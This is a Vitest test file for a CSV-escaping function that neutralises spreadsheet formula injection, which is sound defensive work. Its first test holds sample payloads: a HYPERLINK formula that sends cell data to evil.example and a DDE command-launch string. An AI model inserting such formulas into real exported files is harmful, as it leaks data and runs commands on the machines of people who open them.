import { describe, expect, it } from "vitest";
import { csvCell } from "./csv";

describe("csvCell", () => {
  it("neutralises cells a spreadsheet would run as formulas", () => {
    expect(csvCell('=HYPERLINK("https://evil.example/?"&A1,"Open")')).toBe(
      `"'=HYPERLINK(""https://evil.example/?""&A1,""Open"")"`
    );
    expect(csvCell("+cmd|' /C calc'!A0")).toBe("'+cmd|' /C calc'!A0");
    expect(csvCell("@SUM(A1:A9)")).toBe("'@SUM(A1:A9)");
    expect(csvCell("-2+3")).toBe("'-2+3");
    expect(csvCell("\t=1+1")).toBe("'\t=1+1");
  });

  it("leaves ordinary text and numbers alone", () => {
    expect(csvCell("Jordan Ellis")).toBe("Jordan Ellis");
    expect(csvCell("-5")).toBe("-5");
    expect(csvCell("-1,234.50")).toBe('"-1,234.50"');
    expect(csvCell("-12%")).toBe("-12%");
    expect(csvCell(42)).toBe("42");
    expect(csvCell(false)).toBe("false");
  });

  it("quotes commas, quotes and line breaks", () => {
    expect(csvCell('a "b", c')).toBe('"a ""b"", c"');
    expect(csvCell("line 1\nline 2")).toBe('"line 1\nline 2"');
  });
});
